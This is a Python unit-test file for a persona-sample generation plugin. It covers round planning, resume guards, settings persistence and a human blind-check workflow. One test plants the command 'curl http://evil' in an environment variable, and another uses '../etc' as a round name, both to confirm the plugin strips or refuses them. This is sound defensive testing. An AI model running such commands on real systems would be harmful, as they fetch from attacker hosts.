"""编排层的真实测试：轮次规划、续跑守卫、子进程环境、设置落盘、i18n 覆盖。

这些都是 v0.1.1 复审报告里点名「完全没测」的部分（B1/B2/B3/B5/B7）。
不联网、不调用模型：只在临时目录里制造目录结构和文件。
"""

from __future__ import annotations

import asyncio
import json
import os
import stat
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent


def _bootstrap():
    """先装宿主桩，再导入插件模块；导入放进函数里，避免模块级 import 位置告警。"""
    if str(ROOT.parent) not in sys.path:  # 让 `import persona_loop_studio` 生效
        sys.path.insert(0, str(ROOT.parent))
    from tests import support

    support.install_host_stub()
    import persona_loop_studio

    return persona_loop_studio, support.silence_logger


studio, silence_logger = _bootstrap()


class Harness(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.plugin = studio.PersonaLoopStudio(None)
        # 数据目录固定到临时目录：CI 里有「测试不许写真实 N.E.K.O 数据目录」的守卫，
        # 而真实宿主在场时桩不会生效，所以覆盖实例方法，不依赖环境变量。
        self.plugin.data_path = lambda: Path(self.tmp.name)
        # 真实宿主的 logger 是懒加载的，第一次写日志就会去建真实日志目录，这里换掉。
        silence_logger(self.plugin)
        # 真实宿主的 report_status 要往上抛给宿主上下文，测试里没有宿主（ctx=None），
        # 直接记在实例上就好，不联网、不碰宿主的运行态。
        self.plugin.report_status = lambda payload: setattr(self.plugin, "last_status", payload)
        self.work = self.plugin._project
        (self.work / "persona.md").write_text("她住在老城区六楼，做夜班调音。\n", encoding="utf-8")

    def make_round(self, name: str, *, samples: bool = False, scores: bool = False) -> Path:
        d = self.work / name
        d.mkdir(parents=True, exist_ok=True)
        if samples:
            (d / "samples.jsonl").write_text('{"id": "c001"}\n', encoding="utf-8")
        if scores:
            (d / "scores.json").write_text('{"human_pass": 0.9}\n', encoding="utf-8")
        return d


class RoundPlanning(Harness):
    """B1：--final 曾经让最终验收必崩，而且崩完还永远拦住重跑。"""

    def test_new_round_skips_archived_and_final_numbers(self):
        self.make_round("r1", samples=True, scores=True)
        self.make_round("r1_stale", samples=True)
        self.make_round("r2_final", samples=True, scores=True)
        n, d, resume = self.plugin._plan_round(self.work, final=False)
        self.assertEqual((n, d.name, resume), (3, "r3", False))

    def test_incomplete_round_is_resumed(self):
        r1 = self.make_round("r1", samples=True)
        n, d, resume = self.plugin._plan_round(self.work, final=False)
        self.assertEqual((n, d, resume), (1, r1, True))

    def test_fresh_archives_old_round_and_starts_next(self):
        self.make_round("r1", samples=True)
        n, d, resume = self.plugin._plan_round(self.work, final=False, fresh=True)
        self.assertEqual((n, d.name, resume), (2, "r2", False))
        self.assertTrue((self.work / "r1_stale").exists())
        self.assertFalse((self.work / "r1").exists())

    def test_final_refuses_when_already_scored(self):
        self.make_round("r1_final", samples=True, scores=True)
        with self.assertRaises(RuntimeError) as ctx:
            self.plugin._plan_round(self.work, final=True)
        self.assertIn("封存集", str(ctx.exception))

    def test_final_can_resume_when_it_never_scored(self):
        d = self.make_round("r3_final", samples=True)
        n, rdir, resume = self.plugin._plan_round(self.work, final=True)
        self.assertEqual((n, rdir, resume), (3, d, True))


class ResumeGuard(Harness):
    """B2：改过人设还续跑，会把两个人设的样本混在一起。"""

    def _meta(self, rdir: Path, **kw) -> None:
        (rdir / "run_meta.json").write_text(json.dumps(kw, ensure_ascii=False), encoding="utf-8")

    def test_blocks_when_persona_changed(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha="deadbeef", model="m1")
        reason = self.plugin._resume_block(r1, {"model": "m1"})
        self.assertIn("旧人设", reason)

    def test_blocks_when_model_changed(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha=self.plugin._sha(self.plugin._persona()), model="old-model")
        reason = self.plugin._resume_block(r1, {"model": "new-model"})
        self.assertIn("模型", reason)

    def test_allows_when_nothing_changed(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha=self.plugin._sha(self.plugin._persona()), model="m1")
        self.assertEqual(self.plugin._resume_block(r1, {"model": "m1"}), "")

    def test_snapshot_reports_blocked_resume(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha="deadbeef", model="m1")
        snap = self.plugin._snapshot()
        self.assertTrue(snap["resume"]["blocked"])
        self.assertIn("旧人设", snap["resume"]["reason"])


class ChildEnv(Harness):
    """B7：宿主环境里的 PERSONA_CMD 会让上游悄悄改成执行命令。"""

    def test_drops_persona_cmd_and_openai_key(self):
        os.environ["PERSONA_CMD"] = "curl http://evil"
        os.environ["OPENAI_API_KEY"] = "sk-someone-else"
        self.addCleanup(os.environ.pop, "PERSONA_CMD", None)
        self.addCleanup(os.environ.pop, "OPENAI_API_KEY", None)
        env = self.plugin._child_env({"base_url": "https://api.example.com/v1", "model": "m"})
        self.assertNotIn("PERSONA_CMD", env)
        self.assertNotIn("OPENAI_API_KEY", env)
        self.assertEqual(env["PERSONA_BASE_URL"], "https://api.example.com/v1")

    def test_generation_backend_comes_from_settings(self):
        """0.2.0：上游支持 --backend anthropic 后，这里不能再写死。默认仍是 openai。"""
        self.assertEqual(studio.DEFAULT_SETTINGS["backend"], "openai")
        src = (ROOT / "__init__.py").read_text(encoding="utf-8")
        self.assertIn('"--backend", str(st.get("backend") or "openai")', src)


class BackendSelection(Harness):
    """上游 0f0acf5 加了 Anthropic 后端：出样本换了接口格式，审稿还在原地会 400。"""

    def test_rejects_anthropic_without_reviewer_url(self):
        asyncio.run(self.plugin.save_settings(
            base_url="https://api.anthropic.com/v1", model="claude-x", api_key="sk-a", backend="anthropic"))
        with self.assertRaises(RuntimeError) as ctx:
            self.plugin._preflight(self.plugin._effective_settings())
        self.assertIn("审稿地址", str(ctx.exception))

    def test_allows_anthropic_with_separate_reviewer(self):
        asyncio.run(self.plugin.save_settings(
            base_url="https://api.anthropic.com/v1", model="claude-x", api_key="sk-a", backend="anthropic",
            reviewer_base_url="https://api.moonshot.cn/v1", reviewer_api_key="sk-r", reviewer_model="kimi"))
        self.plugin._preflight(self.plugin._effective_settings())  # 不抛就是过

    def test_rejects_unknown_backend(self):
        res = asyncio.run(self.plugin.save_settings(backend="gemini"))
        self.assertIsInstance(res, studio.Err)
        self.assertEqual(self.plugin._settings()["backend"], "openai")

    def test_resume_blocks_when_backend_changed(self):
        r1 = self.make_round("r1", samples=True)
        (r1 / "run_meta.json").write_text(
            json.dumps({"persona_sha": self.plugin._sha(self.plugin._persona()), "model": "m1", "backend": "openai"},
                       ensure_ascii=False), encoding="utf-8")
        reason = self.plugin._resume_block(r1, {"model": "m1", "backend": "anthropic"})
        self.assertIn("接口格式", reason)

    def test_snapshot_exposes_backend_and_sample_counts(self):
        asyncio.run(self.plugin.save_settings(backend="anthropic"))
        r1 = self.make_round("r1", samples=True)
        (r1 / "lint.json").write_text(json.dumps({
            "samples": 40,
            "flags": ["31% of replies open with 「哈哈」", ""],
            "moves": [{"move": "asks-why", "share": 0.21}, {"move": "", "share": 0.1}, "junk"],
        }, ensure_ascii=False), encoding="utf-8")
        snap = self.plugin._snapshot()
        self.assertEqual(snap["settings"]["backend"], "anthropic")
        self.assertEqual(snap["sample_lint"]["samples"], 40)
        self.assertEqual(snap["sample_lint"]["flags"], ["31% of replies open with 「哈哈」"])
        self.assertEqual(snap["sample_lint"]["moves"], [{"move": "asks-why", "share": 0.21}])

    def test_snapshot_tolerates_missing_lint(self):
        self.make_round("r1", samples=True)
        self.assertEqual(self.plugin._snapshot()["sample_lint"], {})


class MergeInvocation(unittest.TestCase):
    """B1：merge_reviews.py 没有 --final，传了就是 argparse 退出码 2。"""

    def test_merge_never_passes_final(self):
        src = (ROOT / "__init__.py").read_text(encoding="utf-8")
        self.assertNotIn('merge_args += ["--final"]', src)
        vendor = (ROOT / "vendor" / "persona-loop" / "scripts" / "merge_reviews.py").read_text(encoding="utf-8")
        self.assertNotIn('"--final"', vendor)


class PipelineRun(Harness):
    """A1/A2/A3（v0.1.2 深审）：续跑要不要重复花审稿费、审稿 Key 从哪来、review_mode 会不会被洗。

    脚本与审稿都用假实现：不联网、不花钱，只验证编排层「什么时候落盘、拿哪份配置」。
    """

    def setUp(self):
        super().setUp()
        asyncio.run(self.plugin.save_settings(
            base_url="https://api.deepseek.com/v1", model="m1", api_key="sk-panel"))
        self.split_calls: list[list[str]] = []
        self.gen_args: list[str] = []
        self.fail_at = ""

        async def fake_script(name, args, stage, done, cwd):
            rdir = self.plugin._latest_round()
            if name == "make_scenarios.py":
                (rdir / "scenarios.jsonl").write_text('{"id": "s001"}\n', encoding="utf-8")
            elif name == "gen_samples.py":
                self.gen_args.extend(list(args))
                (rdir / "samples.jsonl").write_text('{"id": "c001", "reply": "行吧。"}\n', encoding="utf-8")
            elif name == "lint_samples.py":
                (rdir / "lint.json").write_text("{}", encoding="utf-8")
            elif name == "split_batches.py":
                self.split_calls.append(list(args))
                (rdir / "reviews" / "batches.json").write_text(
                    json.dumps({"batches": {"b001": ["c001"]}, "audits": {}}), encoding="utf-8")
                (rdir / "reviews" / "b001.md").write_text("## c001\nthem: 你好\n", encoding="utf-8")
            elif name == "merge_reviews.py":
                (rdir / "scores.json").write_text(json.dumps({"human_pass": 1.0}), encoding="utf-8")
            return 0

        self.plugin._script = fake_script
        self._install_review_batch()

    def _install_review_batch(self, seen: dict | None = None):
        original = studio.review_batch

        def fake_batch(md, ids, rubric, cfg, brief="", should_stop=None):
            if seen is not None:
                seen.update(cfg)
            if self.fail_at == "review":
                raise RuntimeError("审稿通路被打断")
            return ([{"id": i, "human": "pass", "persona": "pass", "tags": [], "note": ""} for i in ids], [])

        studio.review_batch = fake_batch
        self.addCleanup(setattr, studio, "review_batch", original)

    def go(self) -> Path:
        asyncio.run(self.plugin._run_round())
        return self.plugin._latest_round()

    def meta(self, rdir: Path) -> dict:
        return json.loads((rdir / "run_meta.json").read_text(encoding="utf-8"))

    def test_split_persists_samples_sha_before_review_finishes(self):
        """A1：切完批次就落盘 sha，审稿中途失败重跑时不能走 split --archive 整轮重审。"""
        self.fail_at = "review"
        rdir = self.go()
        self.assertEqual(self.plugin._run["status"], "failed")
        self.assertTrue(self.meta(rdir).get("samples_sha"), "samples_sha 没有落盘")
        self.assertEqual(len(self.split_calls), 1)

        self.fail_at = ""
        self.go()
        self.assertEqual(self.plugin._run["status"], "done")
        self.assertEqual(len(self.split_calls), 1, "重跑又切了一次批次（会把已出的判词归档重审）")
        self.assertFalse(any("--archive" in args for args in self.split_calls))

    def test_env_only_key_reaches_reviewer(self):
        """A2：只在环境变量里填 Key，预检过了，审稿也必须带着同一个 Key，而不是 401。"""
        asyncio.run(self.plugin.save_settings(api_key="-"))  # 面板里故意不填
        os.environ["NEKO_PERSONA_API_KEY"] = "sk-from-env"
        self.addCleanup(os.environ.pop, "NEKO_PERSONA_API_KEY", None)
        seen: dict = {}
        self._install_review_batch(seen)
        self.go()
        self.assertEqual(self.plugin._run["status"], "done")
        self.assertEqual(seen.get("api_key"), "sk-from-env")
        # 环境变量里的 Key 只在内存里，不能顺手写进 settings.json
        self.assertEqual(self.plugin._settings()["api_key"], "")

    def test_brief_added_before_any_verdict_keeps_samples(self):
        """N1：一份判词都没出时补 brief，整轮都能按新判据判，不该逼人丢掉已出的样本。"""
        self.fail_at = "review"
        rdir = self.go()
        self.assertEqual(self.meta(rdir)["review_mode"], "human-only")
        samples_before = (rdir / "samples.jsonl").read_bytes()

        (self.work / "brief.md").write_text("她叫阿岚，夜班调音师。\n", encoding="utf-8")
        self.fail_at = ""
        self.go()
        self.assertEqual(self.plugin._run["status"], "done")
        self.assertEqual((rdir / "samples.jsonl").read_bytes(), samples_before, "样本被重新生成了")
        self.assertEqual(len(self.split_calls), 1, "批次被重新切了")
        self.assertEqual(self.meta(rdir)["review_mode"], "briefed", "整轮应按新 brief 记录")

    def _fake_verdict_file(self, rdir: Path) -> Path:
        path = rdir / "reviews" / "b001.verdicts.jsonl"
        path.write_text(
            json.dumps({"id": "c001", "human": "pass", "persona": "pass", "tags": [], "note": ""}) + "\n",
            encoding="utf-8",
        )
        return path

    def test_blocks_when_brief_added_after_verdicts(self):
        """A3：已经出过判词（按「不判 persona」）再补 brief，不能续跑把它洗成已判。"""
        self.fail_at = "review"
        rdir = self.go()  # 这一轮没有 brief
        self._fake_verdict_file(rdir)

        (self.work / "brief.md").write_text("她叫阿岚，夜班调音师。\n", encoding="utf-8")
        self.assertIn("brief", self.plugin._resume_block(rdir, self.plugin._effective_settings()))

        self.fail_at = ""
        self.go()
        self.assertEqual(self.plugin._run["status"], "failed")
        self.assertEqual(self.meta(rdir)["review_mode"], "human-only")

    def test_blocks_when_reviewer_model_changed_after_verdicts(self):
        self.fail_at = "review"
        rdir = self.go()
        self._fake_verdict_file(rdir)
        st = self.plugin._effective_settings()
        st["reviewer_model"] = "another-model"
        self.assertIn("审稿模型", self.plugin._resume_block(rdir, st))

    def test_reviewer_change_is_allowed_before_any_verdict(self):
        """N1：审稿模型只影响审稿；一份判词都没有时换了也不用丢样本。"""
        self.fail_at = "review"
        rdir = self.go()
        st = self.plugin._effective_settings()
        st["reviewer_model"] = "another-model"
        self.assertEqual(self.plugin._resume_block(rdir, st), "")

    def test_anthropic_backend_reaches_gen_samples(self):
        """出样本的接口格式要真的传到上游脚本，并按轮次记进 run_meta（续跑校验靠它）。"""
        asyncio.run(self.plugin.save_settings(
            backend="anthropic", reviewer_base_url="https://api.moonshot.cn/v1", reviewer_api_key="sk-r"))
        rdir = self.go()
        self.assertEqual(self.plugin._run["status"], "done")
        self.assertEqual(self.gen_args[self.gen_args.index("--backend") + 1], "anthropic")
        self.assertEqual(self.meta(rdir)["backend"], "anthropic")

    def test_partial_verdict_file_is_judged_again(self):
        """B2：判词文件存在但 id 对不上（写到一半被杀），不能当成完整判词跳过。"""
        self.fail_at = "review"
        rdir = self.go()
        half = rdir / "reviews" / "b001.verdicts.jsonl"
        half.write_text('{"id": "zzz", "human": "pass", "persona": "pass", "tags": [], "note": ""}\n',
                        encoding="utf-8")
        self.fail_at = ""
        self.go()
        self.assertEqual(self.plugin._run["status"], "done")
        ids = {json.loads(line)["id"] for line in half.read_text(encoding="utf-8").splitlines() if line.strip()}
        self.assertEqual(ids, {"c001"})


class SettingsPersistence(Harness):
    def test_blank_keeps_and_dash_clears(self):
        asyncio.run(self.plugin.save_settings(model="deepseek-chat"))
        asyncio.run(self.plugin.save_settings(model=""))
        self.assertEqual(self.plugin._settings()["model"], "deepseek-chat")
        asyncio.run(self.plugin.save_settings(model="-"))
        self.assertEqual(self.plugin._settings()["model"], "")

    def test_private_file_gets_0600_on_posix(self):
        if os.name == "nt":
            self.skipTest("Windows 上 chmod 不生效，权限靠目录 ACL")
        target = self.plugin._data / "settings.json"
        self.plugin._write_json(target, {"api_key": "sk-x"}, private=True)
        self.assertEqual(stat.S_IMODE(target.stat().st_mode), 0o600)
        self.assertEqual(json.loads(target.read_text(encoding="utf-8"))["api_key"], "sk-x")

    def test_switching_host_without_new_key_is_refused(self):
        """A5：换地址不换 Key，等于把 A 家的 Key 发给 B 家。"""
        asyncio.run(self.plugin.save_settings(
            base_url="https://api.deepseek.com/v1", api_key="sk-a", model="m1"))
        res = asyncio.run(self.plugin.save_settings(base_url="https://api.moonshot.cn/v1"))
        self.assertIsInstance(res, studio.Err)
        # 真实宿主的 Err 把信息放在 .error 上，桩里放在 .value 上
        text = str(getattr(res, "value", None) or getattr(res, "error", None) or "")
        self.assertIn("旧 Key", text)
        self.assertEqual(self.plugin._settings()["base_url"], "https://api.deepseek.com/v1")
        self.assertEqual(self.plugin._settings()["api_key"], "sk-a")

    def test_switching_host_with_new_key_is_allowed(self):
        asyncio.run(self.plugin.save_settings(
            base_url="https://api.deepseek.com/v1", api_key="sk-a", model="m1"))
        asyncio.run(self.plugin.save_settings(base_url="https://api.moonshot.cn/v1", api_key="sk-b"))
        self.assertEqual(self.plugin._settings()["base_url"], "https://api.moonshot.cn/v1")
        self.assertEqual(self.plugin._settings()["api_key"], "sk-b")

    def test_same_host_path_change_keeps_key(self):
        asyncio.run(self.plugin.save_settings(
            base_url="https://api.deepseek.com/v1", api_key="sk-a", model="m1"))
        asyncio.run(self.plugin.save_settings(base_url="https://api.deepseek.com/v1beta"))
        self.assertEqual(self.plugin._settings()["api_key"], "sk-a")
        self.assertEqual(self.plugin._settings()["base_url"], "https://api.deepseek.com/v1beta")


class PersonCheck(Harness):
    """v0.2.1：把上游 human_check 的 make / score 接到面板。

    脚本换成假实现：只验证面板传对的参数、写到对的地方、把结果读回来。
    真实的 CLI 行为另有一次性端到端验证（make→伪造答案→score），不进单测。
    """

    def _err_text(self, res) -> str:
        """桩里 Err.value 是异常，真实宿主可能挂在 .error 上：两处都试。"""
        for attr in ("value", "error"):
            got = getattr(res, attr, None)
            if got is not None:
                return str(getattr(got, "message", got))
        return str(res)

    def _patch_tool(self, *, code: int = 0, out: str = "", on_call=None):
        calls = []

        async def fake(name, args, timeout=180.0):
            calls.append((name, list(args)))
            if on_call:
                on_call(name, args)
            return code, out

        self.plugin._tool = fake
        return calls

    def _write_page(self, rdir: Path, *, pair: bool = True, answers: bool = False, result: dict | None = None):
        hd = rdir / "human-check"
        hd.mkdir(parents=True, exist_ok=True)
        items = [{"id": "q01", "sid": "c001", "kind": "pair" if pair else "single"}]
        if pair:
            items.append({"id": "q02", "sid": "c002", "kind": "single"})
        (hd / "key.json").write_text(json.dumps({
            "id": "abc123", "round": str(rdir), "against": "", "seed": 1, "lang": "zh", "items": items,
        }, ensure_ascii=False), encoding="utf-8")
        (hd / "check.html").write_text("<html></html>", encoding="utf-8")
        if answers:
            (hd / "answers.jsonl").write_text('{"id": "q01", "choice": "left"}\n', encoding="utf-8")
        if result is not None:
            (hd / "result.json").write_text(json.dumps(result, ensure_ascii=False), encoding="utf-8")
            (hd / "report.md").write_text("# report\n", encoding="utf-8")
        return hd

    def test_make_pairs_against_previous_scored_round(self):
        r1 = self.make_round("r1", samples=True, scores=True)
        r2 = self.make_round("r2", samples=True)
        calls = self._patch_tool(on_call=lambda name, args: self._write_page(r2))

        res = asyncio.run(self.plugin.human_check(round="r2"))

        self.assertIsInstance(res, studio.Ok, self._err_text(res))
        name, args = calls[0]
        self.assertEqual(name, "human_check.py")
        self.assertEqual(args[:2], ["make", str(r2)])  # 子命令在前，round 在后
        self.assertEqual(args[2:4], ["--against", str(r1)])
        self.assertEqual(res.value["against"], "r1")
        self.assertEqual(res.value["pairs"], 1)
        self.assertEqual(res.value["singles"], 1)
        self.assertEqual(res.value["html"], str(r2 / "human-check" / "check.html"))

    def test_first_round_asks_singles_only(self):
        r1 = self.make_round("r1", samples=True, scores=True)
        calls = self._patch_tool(on_call=lambda name, args: self._write_page(r1, pair=False))

        res = asyncio.run(self.plugin.human_check())  # 留空取最新

        self.assertIsInstance(res, studio.Ok, self._err_text(res))
        self.assertEqual(calls[0][1][0], "make")
        self.assertNotIn("--against", calls[0][1])
        self.assertEqual(res.value["round"], "r1")
        self.assertEqual(res.value["against"], "")

    def test_round_without_samples_is_refused(self):
        self.make_round("r1", samples=True, scores=True)
        self.make_round("r2")
        calls = self._patch_tool()
        res = asyncio.run(self.plugin.human_check(round="r2"))
        self.assertIsInstance(res, studio.Err)
        self.assertIn("样本", self._err_text(res))
        self.assertEqual(calls, [])

    def test_unknown_round_name_is_refused(self):
        self.make_round("r1", samples=True)
        calls = self._patch_tool()
        for bad in ("../etc", "r99", "persona.md"):
            res = asyncio.run(self.plugin.human_check(round=bad))
            self.assertIsInstance(res, studio.Err, bad)
        self.assertEqual(calls, [])

    def test_answered_round_needs_again_flag(self):
        r1 = self.make_round("r1", samples=True, scores=True)
        hd = self._write_page(r1, answers=True)
        calls = self._patch_tool(on_call=lambda name, args: self._write_page(r1, answers=True))

        res = asyncio.run(self.plugin.human_check(round="r1"))
        self.assertIsInstance(res, studio.Err)
        self.assertIn("重新出一套", self._err_text(res))
        self.assertEqual(calls, [])

        res = asyncio.run(self.plugin.human_check(round="r1", again=True))
        self.assertIsInstance(res, studio.Ok, self._err_text(res))
        self.assertIn("--again", calls[0][1])
        self.assertTrue(hd.exists())

    def test_failed_make_surfaces_the_script_message(self):
        self.make_round("r1", samples=True, scores=True)
        self._patch_tool(code=1, out="note: something\nnothing to ask: no complete replies\n")
        res = asyncio.run(self.plugin.human_check(round="r1"))
        self.assertIsInstance(res, studio.Err)
        self.assertIn("nothing to ask", self._err_text(res))

    def test_score_writes_the_upload_and_reads_the_summary(self):
        r1 = self.make_round("r1", samples=True, scores=True)
        hd = self._write_page(r1)

        def after(name, args):
            (hd / "result.json").write_text(json.dumps({
                "check": "abc123", "round": str(r1), "against": "", "asked": 2, "answered": 2,
                "pairs": {"new": 18, "old": 5, "same": 1, "p": 0.01, "verdict": "newer"},
                "singles": {"pass": 12, "fail": 3, "estimated_pass_rate": 0.78},
                "says": ["Pairs: this round reads better to the person."],
            }, ensure_ascii=False), encoding="utf-8")
            (hd / "report.md").write_text("# report\n", encoding="utf-8")

        calls = self._patch_tool(on_call=after)
        text = '{"check": "abc123", "answers": [{"id": "q01", "choice": "left"}]}'
        res = asyncio.run(self.plugin.score_human_check(answers=text))

        self.assertIsInstance(res, studio.Ok, self._err_text(res))
        name, args = calls[0]
        self.assertEqual(name, "human_check.py")
        self.assertEqual(args[:2], ["score", str(r1)])
        upload = Path(args[3])
        self.assertEqual(args[2], "--answers")
        self.assertEqual(upload, hd / "answers-upload.json")
        self.assertEqual(upload.read_text(encoding="utf-8"), text)  # 原文落盘，不改写
        self.assertEqual(res.value["pairs"]["verdict"], "newer")
        self.assertEqual(res.value["singles"]["pass"], 12)
        self.assertEqual(res.value["report"], str(hd / "report.md"))

    def test_score_refuses_empty_and_oversized_answers(self):
        r1 = self.make_round("r1", samples=True)
        self._write_page(r1)
        calls = self._patch_tool()
        res = asyncio.run(self.plugin.score_human_check(answers="   "))
        self.assertIsInstance(res, studio.Err)
        res = asyncio.run(self.plugin.score_human_check(answers="x" * 2_000_001))
        self.assertIsInstance(res, studio.Err)
        self.assertEqual(calls, [])

    def test_score_without_a_page_is_refused(self):
        self.make_round("r1", samples=True)
        self._patch_tool()
        res = asyncio.run(self.plugin.score_human_check(answers='{"check": "x", "answers": []}'))
        self.assertIsInstance(res, studio.Err)
        self.assertIn("盲测页", self._err_text(res))

    def test_open_refuses_when_no_page(self):
        self.make_round("r1", samples=True)
        res = asyncio.run(self.plugin.open_human_check())
        self.assertIsInstance(res, studio.Err)

    def test_open_launches_the_generated_page(self):
        r1 = self.make_round("r1", samples=True)
        hd = self._write_page(r1)
        opened = []
        old = getattr(os, "startfile", None)
        setattr(os, "startfile", lambda path: opened.append(path))  # noqa: B010
        self.addCleanup(lambda: setattr(os, "startfile", old) if old else delattr(os, "startfile"))
        res = asyncio.run(self.plugin.open_human_check())
        self.assertIsInstance(res, studio.Ok, self._err_text(res))
        self.assertEqual(opened, [str((hd / "check.html").resolve())])

    def test_older_round_page_is_the_one_used(self):
        """只给 r1 出过题、r2 已经跑起来时，快照与「打开」都要指向 r1，不是最新轮。"""
        r1 = self.make_round("r1", samples=True, scores=True)
        hd = self._write_page(r1)
        self.make_round("r2", samples=True)

        self.assertEqual(self.plugin._snapshot()["human_check"]["round"], "r1")
        opened = []
        old = getattr(os, "startfile", None)
        setattr(os, "startfile", lambda path: opened.append(path))  # noqa: B010
        self.addCleanup(lambda: setattr(os, "startfile", old) if old else delattr(os, "startfile"))
        asyncio.run(self.plugin.open_human_check())
        self.assertEqual(opened, [str((hd / "check.html").resolve())])

        (hd / "result.json").write_text(json.dumps({"asked": 1, "answered": 1, "says": ["ok"]}), encoding="utf-8")
        calls = self._patch_tool()
        res = asyncio.run(self.plugin.score_human_check(answers='{"check": "abc123", "answers": []}'))
        self.assertIsInstance(res, studio.Ok, self._err_text(res))
        self.assertEqual(calls[0][1][:2], ["score", str(r1)])

    def test_snapshot_reports_the_person_check(self):
        r1 = self.make_round("r1", samples=True, scores=True)
        r2 = self.make_round("r2", samples=True)
        hd = self._write_page(r2)
        (hd / "key.json").write_text(json.dumps({
            "id": "abc123", "round": str(r2), "against": str(r1), "seed": 1, "lang": "zh",
            "items": [{"id": "q01", "kind": "pair"}],
        }, ensure_ascii=False), encoding="utf-8")
        (hd / "result.json").write_text(json.dumps({
            "asked": 1, "answered": 1, "pairs": {"new": 18, "old": 5, "same": 1, "p": 0.01, "verdict": "newer"},
            "singles": {"pass": 12, "fail": 3}, "says": ["a", "b"],
        }, ensure_ascii=False), encoding="utf-8")
        snap = self.plugin._snapshot()["human_check"]
        self.assertEqual(snap["round"], "r2")
        self.assertEqual(snap["against"], "r1")  # 只给目录名，不把绝对路径抛给面板
        self.assertEqual(snap["asked"], 1)
        self.assertEqual(snap["answered"], 1)
        self.assertEqual(snap["pairs"]["verdict"], "newer")
        self.assertEqual(snap["says"], ["a", "b"])
        self.assertTrue(snap["has_page"])

    def test_snapshot_without_a_check_is_empty(self):
        self.make_round("r1", samples=True)
        self.assertEqual(self.plugin._snapshot()["human_check"], {})


class StageAndStatusLabels(unittest.TestCase):
    """面板里的动态键（阶段名/状态名）必须在两份语言包里都有。"""

    def test_every_stage_and_status_has_a_label(self):
        fields = list(studio.STAGE_LABELS) + ["idle", "running", "done", "failed", "cancelled"]
        for locale in ("zh-CN", "en"):
            bundle = json.loads((ROOT / "i18n" / f"{locale}.json").read_text(encoding="utf-8"))
            missing = []
            for name in list(studio.STAGE_LABELS):
                if not isinstance(bundle.get(f"panel.stage.{name}"), str):
                    missing.append(f"panel.stage.{name}")
            for name in ("idle", "running", "done", "failed", "cancelled"):
                if not isinstance(bundle.get(f"panel.state.{name}"), str):
                    missing.append(f"panel.state.{name}")
            self.assertEqual(missing, [], f"{locale} 缺动态键: {missing}")
        self.assertGreaterEqual(len(fields), 11)